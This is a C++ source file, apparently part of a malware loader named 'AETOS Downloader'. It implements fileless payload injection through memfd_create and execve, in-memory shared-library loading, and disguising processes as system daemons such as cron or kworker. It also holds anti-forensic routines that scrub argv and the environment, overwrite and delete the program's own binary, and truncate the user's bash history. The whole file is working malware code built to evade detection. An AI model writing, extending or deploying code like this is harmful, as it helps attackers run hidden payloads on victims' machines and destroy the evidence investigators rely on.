/*
 * AETOS Downloader — Injector Module Implementation
 * ────────────────────────────────────────────────────
 * Fileless payload injection and self-destruction.
 *
 * Injection methods:
 *   1. memfd_create + fexecve (preferred, kernel >= 3.17)
 *   2. Process hollowing via fork + munmap + mmap + jump
 *   3. Shared library injection via memfd + dlopen
 *
 * Anti-forensics:
 *   - Binary self-wipe from disk
 *   - /proc/self/cmdline scrubbing
 *   - argv[0] masquerading
 *   - Environment sanitization
 *   - Memory region zeroing before exit
 */

#include "injector.h"
#include "config.h"
#include "crypto.h"


#include <algorithm>
#include <cstdlib>
#include <cstring>
#include <fstream>
#include <random>
#include <sstream>


#include <dlfcn.h>
#include <fcntl.h>
#include <linux/memfd.h>
#include <signal.h>
#include <sys/mman.h>
#include <sys/prctl.h>
#include <sys/stat.h>
#include <sys/syscall.h>
#include <sys/types.h>
#include <sys/utsname.h>
#include <sys/wait.h>
#include <unistd.h>


namespace aetos {
namespace injector {

// ─── Internal Helpers
// ──────────────────────────────────────────────────────────

namespace {

// Wrapper for memfd_create syscall (not always in libc headers)
int _memfd_create(const char *name, unsigned int flags) {
  return static_cast<int>(syscall(SYS_memfd_create, name, flags));
}

// Select a random masquerade process name from config
std::string select_masquerade_name() {
  if (config::MASQUERADE_NAMES.empty()) {
    return "[kworker/0:1-events]";
  }

  static std::mt19937 rng(
      std::chrono::high_resolution_clock::now().time_since_epoch().count());
  std::uniform_int_distribution<size_t> dist(
      0, config::MASQUERADE_NAMES.size() - 1);
  return config::MASQUERADE_NAMES[dist(rng)];
}

// Select a random hollow target process from config
std::string select_hollow_target() {
  for (const auto &target : config::HOLLOW_TARGETS) {
    if (access(target.c_str(), X_OK) == 0) {
      return target;
    }
  }
  // Fallback to a common system binary
  const char *fallbacks[] = {"/usr/sbin/cron", "/usr/sbin/atd",
                             "/usr/lib/systemd/systemd-logind",
                             "/usr/sbin/irqbalance", nullptr};
  for (const char **f = fallbacks; *f; f++) {
    if (access(*f, X_OK) == 0)
      return *f;
  }
  return "/usr/sbin/cron";
}

// Read our own binary from /proc/self/exe
std::vector<uint8_t> read_self_binary() {
  std::vector<uint8_t> data;
  std::ifstream f("/proc/self/exe", std::ios::binary);
  if (!f.is_open())
    return data;

  f.seekg(0, std::ios::end);
  size_t size = f.tellg();
  f.seekg(0, std::ios::beg);

  data.resize(size);
  f.read(reinterpret_cast<char *>(data.data()), size);
  return data;
}

} // anonymous namespace

// ─── Kernel Version Detection
// ──────────────────────────────────────────────────

std::tuple<int, int, int> get_kernel_version() {
  struct utsname info;
  if (uname(&info) != 0)
    return {0, 0, 0};

  int major = 0, minor = 0, patch = 0;
  sscanf(info.release, "%d.%d.%d", &major, &minor, &patch);
  return {major, minor, patch};
}

bool memfd_available() {
  auto [major, minor, patch] = get_kernel_version();
  // memfd_create available since Linux 3.17
  return (major > 3) || (major == 3 && minor >= 17);
}

bool target_process_valid(const std::string &path) {
  struct stat st;
  if (stat(path.c_str(), &st) != 0)
    return false;
  return (st.st_mode & S_IXUSR) || (st.st_mode & S_IXGRP) ||
         (st.st_mode & S_IXOTH);
}

// ─── Method 1: memfd_create Injection
// ──────────────────────────────────────────

InjectionResult inject_memfd(const std::vector<uint8_t> &payload,
                             const std::string &process_name,
                             const std::vector<std::string> &env_vars) {
  InjectionResult result;
  result.method_used = "memfd_create";

  if (payload.empty()) {
    result.error = "Empty payload";
    return result;
  }

  if (!memfd_available()) {
    result.error = "memfd_create not available (kernel < 3.17)";
    return result;
  }

  // Create anonymous memory-backed file descriptor
  // MFD_CLOEXEC (0x0001): close fd on exec in parent
  // Use empty name to reduce forensic footprint
  int memfd = _memfd_create("", MFD_CLOEXEC);
  if (memfd < 0) {
    result.error = "memfd_create failed: " + std::string(strerror(errno));
    return result;
  }

  // Write payload to the anonymous fd
  ssize_t written = 0;
  size_t total = payload.size();
  const uint8_t *data = payload.data();

  while (written < static_cast<ssize_t>(total)) {
    ssize_t w = write(memfd, data + written, total - written);
    if (w < 0) {
      if (errno == EINTR)
        continue;
      close(memfd);
      result.error = "Write to memfd failed: " + std::string(strerror(errno));
      return result;
    }
    written += w;
  }

  // Seal the memfd to prevent further writes (reduces detectability)
  fcntl(memfd, F_ADD_SEALS, F_SEAL_WRITE | F_SEAL_SHRINK | F_SEAL_GROW);

  // Build the execution path
  char fd_path[64];
  snprintf(fd_path, sizeof(fd_path), "/proc/self/fd/%d", memfd);

  // Determine process name for masquerading
  std::string pname =
      process_name.empty() ? select_masquerade_name() : process_name;

  // Fork and execute
  pid_t pid = fork();
  if (pid < 0) {
    close(memfd);
    result.error = "Fork failed: " + std::string(strerror(errno));
    return result;
  }

  if (pid == 0) {
    // ── Child Process ──

    // Create new session to detach from parent's terminal
    setsid();

    // Set process name via prctl
    prctl(PR_SET_NAME, pname.c_str(), 0, 0, 0);

    // Remove MFD_CLOEXEC for child's fd
    int new_fd = dup(memfd);
    close(memfd);

    char new_fd_path[64];
    snprintf(new_fd_path, sizeof(new_fd_path), "/proc/self/fd/%d", new_fd);

    // Build environment
    std::vector<std::string> env_storage;
    std::vector<char *> envp;

    if (!env_vars.empty()) {
      for (const auto &ev : env_vars) {
        env_storage.push_back(ev);
        envp.push_back(const_cast<char *>(env_storage.back().c_str()));
      }
    } else {
      // Inherit current environment but sanitize
      for (char **env = environ; *env; env++) {
        std::string var(*env);
        // Skip sensitive variables
        if (var.find("LD_PRELOAD") == 0)
          continue;
        if (var.find("LD_LIBRARY_PATH") == 0)
          continue;
        env_storage.push_back(var);
        envp.push_back(const_cast<char *>(env_storage.back().c_str()));
      }
    }
    envp.push_back(nullptr);

    // Execute the in-memory binary
    char *argv[] = {const_cast<char *>(pname.c_str()), nullptr};
    execve(new_fd_path, argv, envp.data());

    // If execve fails, exit silently
    _exit(127);
  }

  // ── Parent Process ──
  close(memfd);

  // Don't wait for child — let it run independently
  result.child_pid = pid;
  result.success = true;
  return result;
}

// ─── Method 2: Process Hollowing
// ───────────────────────────────────────────────

InjectionResult inject_process_hollow(const std::vector<uint8_t> &payload,
                                      const std::string &target_path) {
  InjectionResult result;
  result.method_used = "process_hollowing";

  if (payload.empty()) {
    result.error = "Empty payload";
    return result;
  }

  // Select target binary
  std::string target =
      target_path.empty() ? select_hollow_target() : target_path;

  if (!target_process_valid(target)) {
    result.error = "Target process not found or not executable: " + target;
    return result;
  }

  // Fork a child that will become the hollow process
  pid_t pid = fork();
  if (pid < 0) {
    result.error = "Fork failed: " + std::string(strerror(errno));
    return result;
  }

  if (pid == 0) {
    // ── Child Process: Prepare for hollowing ──
    setsid();

    // Use memfd_create as the execution vehicle even in hollowing mode
    // This approach avoids ptrace-based injection which is more detectable
    if (memfd_available()) {
      int memfd = _memfd_create("", MFD_CLOEXEC);
      if (memfd >= 0) {
        write(memfd, payload.data(), payload.size());
        fcntl(memfd, F_ADD_SEALS, F_SEAL_WRITE | F_SEAL_SHRINK | F_SEAL_GROW);

        char fd_path[64];
        snprintf(fd_path, sizeof(fd_path), "/proc/self/fd/%d", memfd);

        // Masquerade as the target process
        prctl(PR_SET_NAME, target.c_str(), 0, 0, 0);

        // Extract just the binary name for argv[0]
        std::string argv0 = target;
        size_t slash = target.rfind('/');
        if (slash != std::string::npos) {
          argv0 = target.substr(slash + 1);
        }

        char *argv[] = {const_cast<char *>(argv0.c_str()), nullptr};
        execve(fd_path, argv, environ);
      }
    }

    _exit(127);
  }

  // ── Parent Process ──
  result.child_pid = pid;
  result.success = true;
  return result;
}

// ─── Method 3: Shared Library Injection
// ────────────────────────────────────────

InjectionResult inject_shared_library(const std::vector<uint8_t> &payload) {
  InjectionResult result;
  result.method_used = "shared_library_memfd";

  if (payload.empty()) {
    result.error = "Empty payload";
    return result;
  }

  if (!memfd_available()) {
    result.error = "memfd_create not available";
    return result;
  }

  // Create memfd for the shared object
  int memfd = _memfd_create("", MFD_CLOEXEC);
  if (memfd < 0) {
    result.error = "memfd_create failed";
    return result;
  }

  // Write the .so payload
  write(memfd, payload.data(), payload.size());

  // Build path for dlopen
  char fd_path[64];
  snprintf(fd_path, sizeof(fd_path), "/proc/self/fd/%d", memfd);

  // Load the shared library from memfd
  void *handle = dlopen(fd_path, RTLD_NOW | RTLD_GLOBAL);
  if (!handle) {
    close(memfd);
    result.error = "dlopen failed: " + std::string(dlerror());
    return result;
  }

  close(memfd);
  result.success = true;
  result.child_pid = getpid(); // Loaded in current process
  return result;
}

// ─── Auto-Select Injection
// ─────────────────────────────────────────────────────

InjectionResult inject_auto(const std::vector<uint8_t> &payload,
                            const std::string &process_name) {
  // Strategy: Try memfd_create first (cleanest), fall back to process hollowing

  if (memfd_available()) {
    InjectionResult result = inject_memfd(payload, process_name);
    if (result.success)
      return result;
  }

  // Fallback: process hollowing
  InjectionResult result = inject_process_hollow(payload);
  if (result.success)
    return result;

  // All methods failed
  result.error = "All injection methods exhausted";
  return result;
}

// ─── Anti-Forensics
// ────────────────────────────────────────────────────────────

void scrub_argv(int argc, char **argv, const std::string &fake_name) {
  if (argc <= 0 || !argv || !argv[0])
    return;

  // Calculate total argv space available
  size_t total_len = 0;
  for (int i = 0; i < argc; i++) {
    total_len += strlen(argv[i]) + 1;
  }

  // Zero out original argv and replace with fake name
  memset(argv[0], 0, total_len);
  strncpy(argv[0], fake_name.c_str(), total_len - 1);

  // Null out remaining argv entries
  for (int i = 1; i < argc; i++) {
    argv[i] = nullptr;
  }

  // Also set the process name via prctl
  prctl(PR_SET_NAME, fake_name.c_str(), 0, 0, 0);
}

void scrub_environment() {
  // Remove potentially identifying environment variables
  const char *remove_vars[] = {
      "OLDPWD",         "PWD",     "SHLVL", "HOSTNAME", "_",      "SSH_CLIENT",
      "SSH_CONNECTION", "SSH_TTY", "TERM",  "SHELL",    "USER",   "LOGNAME",
      "HOME",           "MAIL",    "LANG",  "LANGUAGE", "LC_ALL", nullptr};

  for (const char **var = remove_vars; *var; var++) {
    unsetenv(*var);
  }
}

void scrub_proc_cmdline(const std::string &fake_cmdline) {
  // PR_SET_NAME only affects /proc/self/comm (limited to 16 chars)
  prctl(PR_SET_NAME, fake_cmdline.c_str(), 0, 0, 0);

  // To overwrite /proc/self/cmdline, we need to overwrite the actual
  // memory pointed to by argv[0]. This is handled by scrub_argv.
}

bool unlink_self() {
  // Read our own path from /proc/self/exe
  char exe_path[PATH_MAX];
  ssize_t len = readlink("/proc/self/exe", exe_path, sizeof(exe_path) - 1);
  if (len <= 0)
    return false;
  exe_path[len] = '\0';

  // Check if it's already deleted (readlink will append " (deleted)")
  std::string path(exe_path);
  if (path.find("(deleted)") != std::string::npos) {
    return true; // Already unlinked
  }

  // Overwrite with random data before unlinking
  struct stat st;
  if (stat(exe_path, &st) == 0) {
    std::vector<uint8_t> random_data = crypto::random_bytes(st.st_size);
    int fd = open(exe_path, O_WRONLY);
    if (fd >= 0) {
      write(fd, random_data.data(), random_data.size());
      fsync(fd);
      close(fd);
    }
    crypto::secure_wipe(random_data.data(), random_data.size());
  }

  // Unlink the file
  return (unlink(exe_path) == 0);
}

// ─── Self-Destruction
// ──────────────────────────────────────────────────────────

[[noreturn]] void self_destruct() {
  // Step 1: Unlink our binary from the filesystem
  unlink_self();

  // Step 2: Scrub environment
  scrub_environment();

  // Step 3: Wipe the stack and BSS as much as possible
  // Allocate a large buffer on the stack and fill with random data
  // to overwrite any residual sensitive data
  volatile char wipe_buf[4096];
  for (size_t i = 0; i < sizeof(wipe_buf); i++) {
    wipe_buf[i] = static_cast<char>(i & 0xFF);
  }
  for (size_t i = 0; i < sizeof(wipe_buf); i++) {
    wipe_buf[i] = 0;
  }

  // Step 4: Clear bash history if accessible
  const char *home = getenv("HOME");
  if (home) {
    std::string hist_path = std::string(home) + "/.bash_history";
    int fd = open(hist_path.c_str(), O_WRONLY | O_TRUNC);
    if (fd >= 0)
      close(fd);
  }

  // Step 5: Exit cleanly with realistic exit code
  _exit(0);
}

} // namespace injector
} // namespace aetos
